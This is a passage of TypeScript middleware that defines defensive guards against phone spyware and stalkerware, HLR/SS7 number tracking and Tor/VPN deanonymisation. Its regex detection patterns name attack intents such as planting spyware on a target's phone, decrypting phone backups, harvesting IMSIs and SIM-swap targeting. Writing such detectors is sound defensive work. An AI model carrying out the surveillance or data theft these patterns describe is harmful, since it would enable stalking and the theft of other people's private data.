        method: String(headers["x-xgo-2fa-method"] ?? ""),
        ts: Number(headers["x-xgo-2fa-ts"] ?? 0),
        sig: String(headers["x-xgo-2fa-sig"] ?? ""),
        freshMinutes,
        methods: this.options.allowEmailMethod
          ? ["totp", "webauthn", "recovery", "email"]
          : ["totp", "webauthn", "recovery"], now });
    const agentOk = verifyAgentAccessAssertion(
      process.env[this.options.agentKeyEnv ?? "AGENT_ACCESS_KEY"] ?? "", {
        agentHash: String(headers["x-xgo-agent-id"] ?? ""),
        userHash,
        ts: Number(headers["x-xgo-agent-ts"] ?? 0),
        sig: String(headers["x-xgo-agent-sig"] ?? ""),
        freshMinutes, now });
    if (userOk && agentOk) {
      this.counts.allowed++; this.counts.agentAllowed++;
      return { allow: true, reasons: [] };
    }
    this.counts.denied++;
    const reasons = [
      ...(!userOk ? ["agent user-access needs fresh signed user 2FA"] : []),
      ...(!agentOk ? ["agent user-access needs signed agent identity"] : []),
    ];
    this.alert(`USER ACCESS AGENT GUARD blocked ${path} from ${input.ip ?? "?"}: ${reasons.join("; ")}`);
    return { allow: this.options.mode === "monitor", status: 403, reasons };
  }
}


// ===== MOBILE COMPROMISE GUARD (MVT-style phone compromise defence) =====
// MVT (Mobile Verification Toolkit) helps check a phone you own for signs
// of compromise/spyware. The danger is misuse: covert spyware/stalkerware,
// forensic extraction from someone else's phone, backup decryption, and
// leaking IOC/forensic reports or device identifiers. This layer sits on
// top of the extra-security user-access layer: it blocks those abuse
// patterns for your own site, blocks mobile forensic/IOC/device-identifier
// leaks in responses, caps device-identifier probing, audits your own
// phone hardening, and can require a DOUBLE LAYER phone-only proof for
// protected areas — (1) a fresh WebAuthn passkey assertion AND (2) a
// separate fresh signed phone-biometric assertion (Face/Fingerprint with
// user verification, iOS/Android phone only, device-bound). Either alone
// is refused when enabled. It never scans, extracts from, or tracks any
// phone, and it holds no biometric data — biometrics stay on the phone;
// only signed assertions from your app are checked. Honest limit: a proxy
// cannot prove a phone is clean; updates, Lockdown Mode/strong device
// settings, rebooting, removing unknown profiles/apps, passkeys and
// expert help (e.g. Amnesty/MVT on your own device) are the backstops.
// Military-grade *style* only — not a certification.
export type MobileCompromiseOptions = {
  mode?: "enforce" | "monitor";
  blockScore?: number;
  allowPaths?: string[];            // own consented device-support endpoints
  allowResponsePaths?: string[];    // genuine consented forensic exports
  maxDistinctDevicesPerHour?: number;
  maxIndicatorsPerResponse?: number;
  requirePhoneBiometricPasskey?: boolean; // double layer, phone only
  protectedPaths?: string[];
  freshMinutes?: number;
  assertionKeyEnv?: string;         // user passkey assertion key (TWO_FACTOR_KEY)
  phoneKeyEnv?: string;             // phone biometric assertion key
};
export function signPhoneBiometricAssertion(key: string, userHash: string,
    deviceHash: string, platform: string, ts: number): string {
  return createHmac("sha256", key)
    .update(`phone-biometric.${userHash}.${deviceHash}.${platform}.${ts}`)
    .digest("hex");
}
export function verifyPhoneBiometricAssertion(key: string, input: {
    userHash?: string; deviceHash?: string; platform?: string;
    method?: string; userVerified?: string; ts?: number; sig?: string;
    freshMinutes?: number; now?: number }): boolean {
  const now = input.now ?? Date.now();
  const platform = String(input.platform ?? "").toLowerCase();
  if (!key || !input.userHash || !input.deviceHash || !input.ts || !input.sig)
    return false;
  // Phone only: desktop/laptop platforms never satisfy this layer.
  if (!["ios", "android"].includes(platform)) return false;
  if (input.method !== "biometric-passkey") return false;
  if (String(input.userVerified ?? "").toLowerCase() !== "true") return false;
  if (Math.abs(now - input.ts) > (input.freshMinutes ?? 10) * 60_000) return false;
  const expected = signPhoneBiometricAssertion(key, input.userHash,
    input.deviceHash, platform, input.ts);
  return input.sig.length === expected.length &&
    timingSafeEqual(Buffer.from(input.sig), Buffer.from(expected));
}
export function inspectMobileCompromisePayload(text: string):
  { score: number; reasons: string[] } {
  let body = String(text || "").slice(0, 262_144).toLowerCase();
  for (let i = 0; i < 2; i++) {
    try { const d = decodeURIComponent(body.replace(/\+/g, " ")); if (d === body) break; body = d; }
    catch { body = body.replace(/\+/g, " "); break; }
  }
  const reasons: string[] = []; let score = 0;
  const hit = (pattern: RegExp, points: number, reason: string) => {
    if (pattern.test(body)) { score += points; reasons.push(reason); }
  };
  hit(/\b(?:mvt|mobile\s+verification\s+toolkit)\b[^.\n]{0,100}\b(?:their|victim|target|spy|covert|secretly|without\s+(?:consent|permission|knowing)|extract|dump)\b|(?:covert|secretly)\b[^.\n]{0,60}\b(?:mvt|check\s+(?:their|the\s+target'?s?)\s+phone)\b/,
    95, "MVT-style covert phone compromise checking of someone else");
  hit(/\b(?:install|plant|deploy|put)\b[^.\n]{0,80}\b(?:spyware|stalkerware|pegasus|graphite|predator|zero[-\s]?click\s+(?:exploit|implant)|implant)\b[^.\n]{0,80}\b(?:phone|iphone|android|their|victim|target)?\b|\b(?:spyware|stalkerware)\b[^.\n]{0,80}\b(?:monitor|track|read|spy\s+on)\b[^.\n]{0,60}\b(?:their|victim|target|partner|phone|messages?)\b/,
    100, "spyware/stalkerware installation or monitoring");
  hit(/\b(?:extract|dump|clone|image|forensic\w*|adb\s+backup|decrypt)\b[^.\n]{0,100}\b(?:their|victim|target|iphone|android|phone)\b[^.\n]{0,80}\b(?:messages?|photos?|location|backup|keybag|data|without\s+(?:consent|passcode))?\b|\b(?:brute[-\s]?force|crack|bypass)\b[^.\n]{0,80}\b(?:iphone|android|phone)\s+(?:backup|passcode|lock|encryption)\b/,
    95, "mobile forensic extraction / backup decryption abuse");
  hit(/\b(?:bypass|disable|remove|defeat)\b[^.\n]{0,80}\b(?:lockdown\s+mode|mdm|device\s+management|play\s+protect|app\s+attest|devicecheck|biometric|face\s?id|fingerprint)\b|\b(?:jailbreak|root)\b[^.\n]{0,80}\b(?:their|victim|target|bypass|hide|spyware|implant)\b/,
    90, "mobile protection / biometric bypass");
  hit(/\b(?:track|locate|monitor|read)\b[^.\n]{0,80}\b(?:their|victim|target|partner'?s?)\s+(?:phone|iphone|android|messages?|location)\b[^.\n]{0,60}\b(?:secretly|covert|without\s+(?:consent|permission|knowing))?\b/,
    90, "covert phone tracking/monitoring");
  hit(/\b(?:ioc|indicator\w*\s+of\s+compromise|spyware\s+(?:process|domain|indicator))\b[^.\n]{0,80}\b(?:their|victim|target|leak|dump|publish|share)\b/,
    85, "mobile compromise IOC harvesting/leaking");
  if (/\b(?:how\s+(?:do|to|can)|protect\w*|prevent\w*|defend\w*|defen[cs]e|stop|block|detect|check\s+my\s+own|my\s+own\s+(?:phone|iphone|android|device)|audit\s+(?:my|our|your\s+own)|harden\w*|secure\s+(?:my|our)|consent|lockdown\s+mode|update\s+my\s+phone)\b/.test(body) &&
      score < 95) score = Math.min(score, 40);
  return { score: Math.min(score, 100), reasons };
}
export function auditMobileCompromise(input: any):
  { ok: boolean; score: number;
    findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] } {
  const text = (typeof input === "string" ? input : JSON.stringify(input ?? {}))
    .toLowerCase().slice(0, 262_144);
  const findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] = [];
  const exposed = (pattern: RegExp, severity: "critical" | "high" | "medium", reason: string, fix: string) => {
    if (pattern.test(text)) findings.push({ severity, reason, fix });
  };
  exposed(/(?:phone|iphone|android|device)\s+(?:is\s+)?(?:jailbroken|rooted)|jailbreak|rooted\s+(?:phone|device)/,
    "critical", "phone is jailbroken/rooted",
    "Remove jailbreak/root, restore stock OS, update — protections are bypassed");
  exposed(/unknown\s+(?:profile|mdm|configuration\s+profile|device\s+management)|profile\s+installed\s+by\s+(?:unknown|someone\s+else)/,
    "critical", "unknown profile/MDM on phone",
    "Remove unknown profiles/MDM; only your own/employer management you recognise");
  exposed(/(?:os|ios|android|system)\s+(?:updates?\s+)?(?:outdated|old|not\s+updated|auto[-\s]?update\s+off)|auto[-\s]?update\s+(?:off|disabled)/,
    "high", "phone OS outdated / auto-update off",
    "Update iOS/Android + apps now; turn automatic updates on");
  exposed(/sideload\w*|unknown\s+(?:apps?|sources?)\s+(?:allowed|enabled)|install\s+unknown\s+apps/,
    "high", "sideloading / unknown apps allowed",
    "Official app stores only; unknown-apps/sideloading off; remove unknown apps");
  exposed(/(?:backup|backups)\s+(?:unencrypted|not\s+encrypted|no\s+password)|unencrypted\s+(?:iphone\s+)?backup/,
    "high", "phone backup unencrypted",
    "Encrypted backups with a strong password stored offline; Advanced Data Protection where available");
  exposed(/(?:passcode|pin)\s+(?:4[-\s]?digit|weak|shared|none|off)|no\s+(?:passcode|screen\s+lock)|biometrics?\s+(?:off|disabled|shared)/,
    "high", "weak/shared phone passcode or biometrics off/shared",
    "Strong alphanumeric passcode, Face/Fingerprint only for you, auto-lock fast");
  exposed(/(?:mvt|forensic|ioc)\s+(?:report|results?)\s+(?:public|shared\s+openly|unencrypted)|device\s+(?:imei|serial|udid)\s+(?:published|shared\s+publicly)/,
    "high", "mobile forensic report / device identifiers exposed",
    "Forensic reports + IMEI/serial/UDID encrypted, least-privilege, short retention");
  const missing = (present: RegExp, severity: "high" | "medium", reason: string, fix: string) => {
    if (!present.test(text)) findings.push({ severity, reason, fix });
  };
  missing(/(?:automatic\s+updates?|auto[-\s]?update)[^.\n]{0,40}(?:on|enabled)|updates?\s+(?:current|up\s+to\s+date)/, "high",
    "no automatic phone updates mentioned", "Automatic iOS/Android + app updates on");
  missing(/lockdown\s+mode|advanced\s+protection|strong\s+device\s+settings/, "medium",
    "no Lockdown Mode / advanced protection mentioned",
    "Lockdown Mode (iPhone) or Advanced Protection/strong settings if at risk");
  missing(/reboot\w*\s+(?:regularly|weekly|daily)|regular\s+reboots?/, "medium",
    "no regular phone reboot mentioned", "Reboot the phone regularly — clears many implants");
  missing(/(?:unknown\s+)?(?:profiles?|apps?|linked\s+devices?)\s+(?:review|checked|removed)|review\w*\s+(?:profiles?|apps?|linked\s+devices?)/, "high",
    "no profile/app/linked-device review mentioned",
    "Review profiles/MDM, installed apps and linked devices; remove unknowns");
  missing(/passkey\w*[^.\n]{0,60}biometric|biometric\w*[^.\n]{0,60}passkey|phone\s+biometric\s+passkey/, "high",
    "no phone biometric passkey mentioned",
    "Passkeys with phone Face/Fingerprint user verification; double layer for sensitive areas");
  missing(/encrypted\s+backups?|advanced\s+data\s+protection/, "high",
    "no encrypted phone backup mentioned", "Encrypted backups / Advanced Data Protection");
  missing(/mvt|mobile\s+verification|expert\s+help|amnesty/, "medium",
    "no own-device compromise check / expert help mentioned",
    "If at risk, MVT on your own device or expert help — a clean result is not proof");
  const score = Math.min(100, findings.reduce((s, f) =>
    s + (f.severity === "critical" ? 30 : f.severity === "high" ? 18 : 8), 0));
  return { ok: !findings.some((f) => f.severity !== "medium"), score, findings };
}
export class MobileCompromiseGuard {
  private options: MobileCompromiseOptions;
  private alert: Alert;
  private counts = { allowed: 0, denied: 0, responseBlocked: 0, phoneAllowed: 0 };
  private devices = new Map<string, Map<string, number>>();
  constructor(options: MobileCompromiseOptions = {},
    alert: Alert = (m) => console.warn("[mobile-compromise]", m)) {
    this.options = options; this.alert = alert;
  }
  stats() { return { ...this.counts }; }
  private allowedPath(path: string, prefixes?: string[]): boolean {
    return (prefixes ?? []).some((prefix) => path.startsWith(normalizePath(prefix)));
  }
  decide(input: { ip?: string; path?: string; query?: string;
      bodyText?: string; headers?: Record<string, any>; now?: number }):
    { allow: boolean; status?: number; score: number; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowPaths)) {
      this.counts.allowed++; return { allow: true, score: 0, reasons: [] };
    }
    const headers = input.headers ?? {};
    const ua = String(headers["user-agent"] ?? "");
    const text = [input.query ?? "", input.bodyText ?? "", ua].join("\n");
    const attack = inspectMobileCompromisePayload(text);
    const reasons = [...attack.reasons]; let score = attack.score;
    if (/\b(?:mvt|mobile-verification-toolkit|pegasus|stalkerware)\b/i.test(ua)) {
      score = Math.max(score, 90); reasons.push("mobile compromise tool user-agent");
    }
    // Cap distinct device identifiers probed per source (hashes only).
    const now = input.now ?? Date.now();
    const ids = [...text.matchAll(/\b(?:imei|serial|udid|device[-\s]?id)\s*[:=]\s*([A-Za-z0-9-]{6,})/gi)]
      .map((m) => createHash("sha256").update(m[1]).digest("hex").slice(0, 16));
    if (ids.length) {
      const source = input.ip ?? "?";
      const seen = this.devices.get(source) ?? new Map<string, number>();
      for (const [id, ts] of seen) if (now - ts > 3_600_000) seen.delete(id);
      for (const id of ids) seen.set(id, now);
      this.devices.set(source, seen);
      if (seen.size > (this.options.maxDistinctDevicesPerHour ?? 20)) {
        score = Math.max(score, 90);
        reasons.push(`device-identifier probing cap (${seen.size}/hour)`);
      }
    }
    // Double layer phone-only biometric passkey for protected areas.
    const protectedPaths = this.options.protectedPaths ??
      ["/account", "/settings", "/profile", "/billing"];
    const isProtected = protectedPaths.some((prefix) =>
      path === normalizePath(prefix) || path.startsWith(normalizePath(prefix) + "/"));
    if (this.options.requirePhoneBiometricPasskey === true && isProtected) {
      const freshMinutes = this.options.freshMinutes ?? 10;
      const userHash = String(headers["x-xgo-2fa-user"] ?? "");
      const passkeyOk = verifyTwoFactorAssertion(
        process.env[this.options.assertionKeyEnv ?? "TWO_FACTOR_KEY"] ?? "", {
          userHash, method: String(headers["x-xgo-2fa-method"] ?? ""),
          ts: Number(headers["x-xgo-2fa-ts"] ?? 0),
          sig: String(headers["x-xgo-2fa-sig"] ?? ""),
          freshMinutes, methods: ["webauthn"], now });
      const phoneOk = verifyPhoneBiometricAssertion(
        process.env[this.options.phoneKeyEnv ?? "PHONE_BIOMETRIC_KEY"] ?? "", {
          userHash, deviceHash: String(headers["x-xgo-phone-device"] ?? ""),
          platform: String(headers["x-xgo-phone-platform"] ?? ""),
          method: String(headers["x-xgo-phone-method"] ?? ""),
          userVerified: String(headers["x-xgo-phone-uv"] ?? ""),
          ts: Number(headers["x-xgo-phone-ts"] ?? 0),
          sig: String(headers["x-xgo-phone-sig"] ?? ""),
          freshMinutes, now });
      if (passkeyOk && phoneOk) this.counts.phoneAllowed++;
      else {
        score = Math.max(score, 90);
        if (!passkeyOk) reasons.push("double layer needs fresh WebAuthn passkey");
        if (!phoneOk) reasons.push("double layer needs fresh phone biometric (phone only)");
      }
    }
    const blockScore = this.options.blockScore ?? 55;
    if (score < blockScore) { this.counts.allowed++; return { allow: true, score, reasons }; }
    this.counts.denied++;
    this.alert(`MOBILE COMPROMISE GUARD blocked ${path} from ${input.ip ?? "?"} (score ${score}): ${reasons.join("; ")}`);
    return { allow: this.options.mode === "monitor", status: 403, score, reasons };
  }
  decideResponse(input: { path?: string; bodyText: string }):
    { block: boolean; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowResponsePaths)) return { block: false, reasons: [] };
    const reasons: string[] = [];
    const body = input.bodyText;
    if (/\b(?:mvt|mobile\s+verification\s+toolkit)\b[^.\n]{0,160}\b(?:detected|ioc|indicator|compromis\w*|spyware|pegasus)\b/i.test(body))
      reasons.push("MVT compromise/IOC result in response");
    if (/\b(?:forensic|device)\s+(?:report|extraction|image)\b[^.\n]{0,160}\b(?:imei|serial|udid|messages?|location|keybag)\b/i.test(body))
      reasons.push("mobile forensic report/device data in response");
    if (/\b(?:imei|udid)\s*[:=]\s*[A-Za-z0-9-]{10,}/i.test(body) &&
        /\b(?:serial|device|phone|iphone|android)\b/i.test(body))
      reasons.push("mobile device identifier in response");
    if (/\b(?:keybag|backup\s+password|decrypted\s+(?:iphone|android|phone)\s+backup)\b/i.test(body))
      reasons.push("mobile backup key/password material in response");
    const indicators = (body.match(/\b(?:ioc|indicator|spyware\s+process|malicious\s+domain)\s*[:#]/gi) ?? []).length;
    if (indicators > (this.options.maxIndicatorsPerResponse ?? 20))
      reasons.push(`bulk mobile compromise indicators in response (${indicators})`);
    const attack = inspectMobileCompromisePayload(body);
    if (attack.score >= (this.options.blockScore ?? 55))
      reasons.push("mobile compromise pattern in response: " + attack.reasons.slice(0, 3).join("; "));
    if (!reasons.length) return { block: false, reasons };
    this.counts.responseBlocked++;
    const hash = createHash("sha256").update(body).digest("hex").slice(0, 12);
    this.alert(`MOBILE COMPROMISE GUARD response ${this.options.mode === "monitor" ? "(monitor) would block" : "blocked"} ${path}: ${reasons.join("; ")} (body sha256:${hash})`);
    return { block: this.options.mode !== "monitor", reasons };
  }
}


// ===== DEEP-HLR GUARD: phone HLR/OSINT lookup defence =====
// Deep HLR lookups query carrier home-location-register data for a phone
// number: carrier/network, ported status, roaming, active/reachable,
// MSC/VLR hints and sometimes IMSI-linked data. Used on other people's
// numbers that is tracking/stalking and SIM-swap targeting fuel. This
// layer blocks Deep-HLR/HLR lookup abuse aimed at your site/users, blocks
// HLR/carrier/roaming/MSC results and bulk numbers in responses, caps
// distinct-number probing per source, and audits your own phone-number
// privacy settings. It never looks up, tracks or profiles any number.
// Honest limit: carriers/brokers already hold HLR data — minimising
// number exposure, carrier PIN + port/SIM freeze, passkeys over SMS and
// masked/rate-limited lookup responses are the backstops.
export type DeepHlrOptions = {
  mode?: "enforce" | "monitor";
  blockScore?: number;
  allowPaths?: string[];            // own consented number-check endpoints
  allowResponsePaths?: string[];    // genuine consented carrier exports
  maxDistinctNumbersPerHour?: number;
  maxNumbersPerResponse?: number;
};
export function inspectDeepHlrPayload(text: string):
  { score: number; reasons: string[] } {
  let body = String(text || "").slice(0, 262_144).toLowerCase();
  for (let i = 0; i < 2; i++) {
    try { const d = decodeURIComponent(body.replace(/\+/g, " ")); if (d === body) break; body = d; }
    catch { body = body.replace(/\+/g, " "); break; }
  }
  const reasons: string[] = []; let score = 0;
  const hit = (pattern: RegExp, points: number, reason: string) => {
    if (pattern.test(body)) { score += points; reasons.push(reason); }
  };
  hit(/\bdeep[-\s]?hlr\b[^.\n]{0,100}\b(?:lookup|check|track|find|their|victim|target|number|phone|carrier|roaming|location)\b|\b(?:lookup|check|track)\b[^.\n]{0,60}\bdeep[-\s]?hlr\b/,
    95, "Deep-HLR phone lookup abuse");
  hit(/\bhlr\s+(?:lookup|query|api|check)\b[^.\n]{0,100}\b(?:their|victim|target|number|phone|bulk|list|carrier|roaming|ported|active)\b|\b(?:bulk|mass)\s+hlr\b/,
    90, "HLR lookup / bulk number checking abuse");
  hit(/\b(?:msc|vlr|hlr|ss7)\b[^.\n]{0,80}\b(?:location|locate|track|where|cell|tower)\b[^.\n]{0,60}\b(?:phone|number|their|victim|target)?\b|\bss7\b[^.\n]{0,80}\b(?:locate|track|intercept|location)\b/,
    100, "MSC/VLR/SS7 phone location tracking");
  hit(/\b(?:carrier|network|ported|roaming|active|reachable)\s+(?:status|check|lookup)\b[^.\n]{0,80}\b(?:their|victim|target|number|phone)\b|\b(?:is|check\s+if)\b[^.\n]{0,60}\b(?:number|phone)\b[^.\n]{0,60}\b(?:roaming|ported|active|online|reachable)\b[^.\n]{0,40}\b(?:their|victim|target)?\b/,
    85, "carrier/roaming/ported status probing of a number");
  hit(/\b(?:imsi|msisdn)\b[^.\n]{0,80}\b(?:lookup|find|get|from\s+(?:phone|number)|their|victim|target)\b|\b(?:get|find)\s+(?:the\s+)?imsi\b/,
    95, "IMSI/MSISDN harvesting from a phone number");
  hit(/\b(?:sim\s*swap|port[-\s]?out|number\s+takeover)\b[^.\n]{0,80}\b(?:hlr|carrier|ported|target|victim|their|check)\b/,
    95, "HLR-assisted SIM-swap/port-out targeting");
  if (/\b(?:how\s+(?:do|to|can)|protect\w*|prevent\w*|defend\w*|defen[cs]e|stop|block|audit\s+(?:my|our|your\s+own)|my\s+own\s+(?:number|phone)|consent|carrier\s+pin|port\s+freeze|sim\s+freeze|privacy)\b/.test(body) &&
      score < 95) score = Math.min(score, 40);
  return { score: Math.min(score, 100), reasons };
}
export function auditDeepHlrPrivacy(input: any):
  { ok: boolean; score: number;
    findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] } {
  const text = (typeof input === "string" ? input : JSON.stringify(input ?? {}))
    .toLowerCase().slice(0, 262_144);
  const findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] = [];
  const exposed = (pattern: RegExp, severity: "critical" | "high" | "medium", reason: string, fix: string) => {
    if (pattern.test(text)) findings.push({ severity, reason, fix });
  };
  exposed(/(?:phone\s+)?number\s+(?:public|published|on\s+(?:website|profile|social))|public\s+(?:phone\s+)?number/,
    "high", "phone number published publicly",
    "Keep personal number private; masked/relay numbers for public contact");
  exposed(/sms[-\s]?(?:only\s+)?(?:2fa|otp|codes?)|2fa\s+by\s+sms/,
    "high", "SMS-only 2FA (SIM-swap/HLR targeting risk)",
    "Passkeys/authenticator 2FA; SMS only as last resort");
  exposed(/no\s+(?:carrier\s+pin|port\s+freeze|sim\s+freeze|account\s+pin)|carrier\s+account\s+(?:no|without)\s+pin/,
    "critical", "no carrier PIN / port-SIM freeze",
    "Carrier account PIN + port/SIM freeze; verbal password with carrier");
  exposed(/(?:hlr|number\s+lookup|phone\s+lookup)\s+(?:endpoint\s+)?(?:unlimited|no\s+rate\s+limit|public)|unlimited\s+(?:hlr|lookup)/,
    "critical", "unlimited HLR/number lookup endpoint",
    "Rate-limit + authenticate lookups; generic masked responses; abuse alerts");
  exposed(/hlr\s+(?:data|results?)\s+(?:shared|published|public|unencrypted)|carrier\s+data\s+shared\s+openly/,
    "high", "HLR/carrier data shared exposed",
    "HLR results encrypted, least-privilege, short retention, never public");
  exposed(/discoverable\s+by\s+(?:phone\s+)?number|anyone\s+can\s+find\s+(?:me|account)\s+by\s+number/,
    "medium", "account discoverable by phone number",
    "Discoverability-by-number off on messaging/social apps");
  const missing = (present: RegExp, severity: "high" | "medium", reason: string, fix: string) => {
    if (!present.test(text)) findings.push({ severity, reason, fix });
  };
  missing(/carrier\s+pin|port\s+freeze|sim\s+freeze/, "high",
    "no carrier PIN/port freeze mentioned", "Carrier PIN + port/SIM freeze");
  missing(/passkey|authenticator\s+(?:2fa|app)/, "high",
    "no passkey/authenticator 2FA mentioned", "Passkeys/authenticator over SMS codes");
  missing(/masked\s+(?:number|numbers|lookup)|number\s+masking|relay\s+number/, "medium",
    "no number masking/relay mentioned", "Masked/relay numbers; never expose personal number");
  missing(/rate[-\s]?limit\w*[^.\n]{0,40}(?:lookup|hlr|number)|lookup[^.\n]{0,40}rate[-\s]?limit/, "high",
    "no lookup rate-limiting mentioned", "Rate-limit + authenticate number/HLR lookups");
  missing(/broker\s+opt[-\s]?out|data[-\s]?broker\s+removal/, "medium",
    "no data-broker opt-out mentioned", "Data-broker opt-outs for number/address listings");
  missing(/generic\s+(?:lookup\s+)?responses?|enumeration[-\s]?safe/, "medium",
    "no generic enumeration-safe lookup response mentioned",
    "Generic responses so lookups cannot confirm carrier/roaming/active status");
  const score = Math.min(100, findings.reduce((s, f) =>
    s + (f.severity === "critical" ? 30 : f.severity === "high" ? 18 : 8), 0));
  return { ok: !findings.some((f) => f.severity !== "medium"), score, findings };
}
export class DeepHlrGuard {
  private options: DeepHlrOptions;
  private alert: Alert;
  private counts = { allowed: 0, denied: 0, responseBlocked: 0 };
  private numbers = new Map<string, Map<string, number>>();
  constructor(options: DeepHlrOptions = {},
    alert: Alert = (m) => console.warn("[deep-hlr]", m)) {
    this.options = options; this.alert = alert;
  }
  stats() { return { ...this.counts }; }
  private allowedPath(path: string, prefixes?: string[]): boolean {
    return (prefixes ?? []).some((prefix) => path.startsWith(normalizePath(prefix)));
  }
  decide(input: { ip?: string; path?: string; query?: string;
      bodyText?: string; headers?: Record<string, any>; now?: number }):
    { allow: boolean; status?: number; score: number; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowPaths)) {
      this.counts.allowed++; return { allow: true, score: 0, reasons: [] };
    }
    const ua = String(input.headers?.["user-agent"] ?? "");
    const text = [input.query ?? "", input.bodyText ?? "", ua].join("\n");
    const attack = inspectDeepHlrPayload(text);
    const reasons = [...attack.reasons]; let score = attack.score;
    if (/\b(?:deep-?hlr|hlr-?lookup|ss7)\b/i.test(ua)) {
      score = Math.max(score, 90); reasons.push("Deep-HLR lookup user-agent");
    }
    const now = input.now ?? Date.now();
    const found = new Set((text.match(/\+?\d[\d\s-]{7,}\d/g) ?? [])
      .map((x) => x.replace(/\D/g, "")).filter((d) => d.length >= 8 && d.length <= 15)
      .map((d) => createHash("sha256").update(d).digest("hex").slice(0, 16)));
    if (found.size) {
      const source = input.ip ?? "?";
      const seen = this.numbers.get(source) ?? new Map<string, number>();
      for (const [id, ts] of seen) if (now - ts > 3_600_000) seen.delete(id);
      for (const id of found) seen.set(id, now);
      this.numbers.set(source, seen);
      if (seen.size > (this.options.maxDistinctNumbersPerHour ?? 20)) {
        score = Math.max(score, 90);
        reasons.push(`HLR number-probing cap (${seen.size}/hour)`);
      }
    }
    const blockScore = this.options.blockScore ?? 55;
    if (score < blockScore) { this.counts.allowed++; return { allow: true, score, reasons }; }
    this.counts.denied++;
    this.alert(`DEEP-HLR GUARD blocked ${path} from ${input.ip ?? "?"} (score ${score}): ${reasons.join("; ")}`);
    return { allow: this.options.mode === "monitor", status: 403, score, reasons };
  }
  decideResponse(input: { path?: string; bodyText: string }):
    { block: boolean; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowResponsePaths)) return { block: false, reasons: [] };
    const reasons: string[] = [];
    const body = input.bodyText;
    if (/\b(?:deep[-\s]?hlr|hlr)\s+(?:result|lookup|data|report)\b[^.\n]{0,180}\b(?:carrier|roaming|ported|msc|vlr|imsi|active|reachable)\b/i.test(body))
      reasons.push("HLR carrier/roaming/MSC result in response");
    if (/\b(?:msc|vlr)\s*[:=]\s*[A-Za-z0-9+.-]{4,}/i.test(body) &&
        /\b(?:phone|number|msisdn|roaming|carrier)\b/i.test(body))
      reasons.push("MSC/VLR phone location hint in response");
    if (/\bimsi\s*[:=]\s*\d{10,15}\b/i.test(body))
      reasons.push("IMSI in response");
    const phones = new Set((body.match(/\+?\d[\d\s-]{7,}\d/g) ?? [])
      .map((x) => x.replace(/\D/g, "")).filter((d) => d.length >= 8 && d.length <= 15));
    if (phones.size > (this.options.maxNumbersPerResponse ?? 10) &&
        /\b(?:hlr|carrier|roaming|ported|msisdn)\b/i.test(body))
      reasons.push(`bulk HLR phone numbers in response (${phones.size})`);
    const attack = inspectDeepHlrPayload(body);
    if (attack.score >= (this.options.blockScore ?? 55))
      reasons.push("Deep-HLR pattern in response: " + attack.reasons.slice(0, 3).join("; "));
    if (!reasons.length) return { block: false, reasons };
    this.counts.responseBlocked++;
    const hash = createHash("sha256").update(body).digest("hex").slice(0, 12);
    this.alert(`DEEP-HLR GUARD response ${this.options.mode === "monitor" ? "(monitor) would block" : "blocked"} ${path}: ${reasons.join("; ")} (body sha256:${hash})`);
    return { block: this.options.mode !== "monitor", reasons };
  }
}


// ===== ANON EYE GUARD: Tor / IP / DNS anonymity defence =====
// "Anon Eye"-style checks probe whether Tor/VPN users can be
// deanonymised: real IP behind Tor/VPN, DNS leaks, WebRTC local/public
// IP pairs, IPv6 leaks and fingerprint correlation. This layer blocks
// deanonymisation and anonymity-abuse aimed at your site/users —
// reveal-real-IP harvesting, WebRTC/DNS leak collection, Tor-exit
// credential/scraping abuse, onion-mirror phishing, DNS tunnelling/
// exfiltration and DNS rebinding to internal addresses — blocks
// IP/DNS/WebRTC leak results in responses, caps distinct-IP probing
// per source (hashes only), and audits your own Tor/IP/DNS privacy
// settings. It never deanonymises, tracks or profiles anyone, and
// never blocks ordinary Tor/VPN visitors from public pages.
// Honest limit: a proxy cannot fix a leaky browser/VPN on the user's
// device — Tor Browser, VPN kill switch, encrypted DNS (DoH/DoT),
// WebRTC/IPv6 leak control and no personal logins over Tor are the
// backstops.
export type AnonEyeOptions = {
  mode?: "enforce" | "monitor";
  blockScore?: number;
  allowPaths?: string[];            // own consented anonymity-check endpoints
  allowResponsePaths?: string[];    // genuine consented leak-test exports
  maxDistinctIpsPerHour?: number;
  maxIpsPerResponse?: number;
};
export function inspectAnonEyePayload(text: string):
  { score: number; reasons: string[] } {
  let body = String(text || "").slice(0, 262_144).toLowerCase();
  for (let i = 0; i < 2; i++) {
    try { const d = decodeURIComponent(body.replace(/\+/g, " ")); if (d === body) break; body = d; }
    catch { body = body.replace(/\+/g, " "); break; }
  }
  const reasons: string[] = []; let score = 0;
  const hit = (pattern: RegExp, points: number, reason: string) => {
    if (pattern.test(body)) { score += points; reasons.push(reason); }
  };
  hit(/\banon[-\s]?eye\b[^.\n]{0,100}\b(?:reveal|track|find|their|victim|target|real\s+ip|deanonym)/,
    95, "Anon Eye deanonymisation abuse");
  hit(/\b(?:reveal|find|get|unmask|deanonym\w*)\b[^.\n]{0,70}\b(?:real\s+ip|true\s+ip|home\s+ip)\b[^.\n]{0,60}\b(?:tor|vpn|proxy|behind|user|their|victim)?\b/,
    95, "reveal real IP behind Tor/VPN");
  hit(/\bwebrtc\b[^.\n]{0,80}\b(?:leak|harvest|collect|real\s+ip|local\s+ip|public\s+ip|behind\s+(?:tor|vpn))\b/,
    90, "WebRTC IP leak harvesting");
  hit(/\bdns\s+leak\b[^.\n]{0,80}\b(?:harvest|collect|their|victim|target|track|log\s+(?:their|users?))\b|\b(?:collect|log|harvest)\b[^.\n]{0,50}\bdns\s+(?:queries|leaks?|resolver)\b[^.\n]{0,50}\b(?:users?|their|victim)\b/,
    90, "DNS leak/query harvesting of users");
  hit(/\btor\s+exit\b[^.\n]{0,80}\b(?:credential|stuffing|scrape|spam|attack|bypass|brute|flood)\b|\b(?:credential\s+stuffing|scraping|spam)\b[^.\n]{0,60}\btor\s+(?:exit|nodes?)\b/,
    90, "Tor-exit anonymity abuse (stuffing/scraping/spam)");
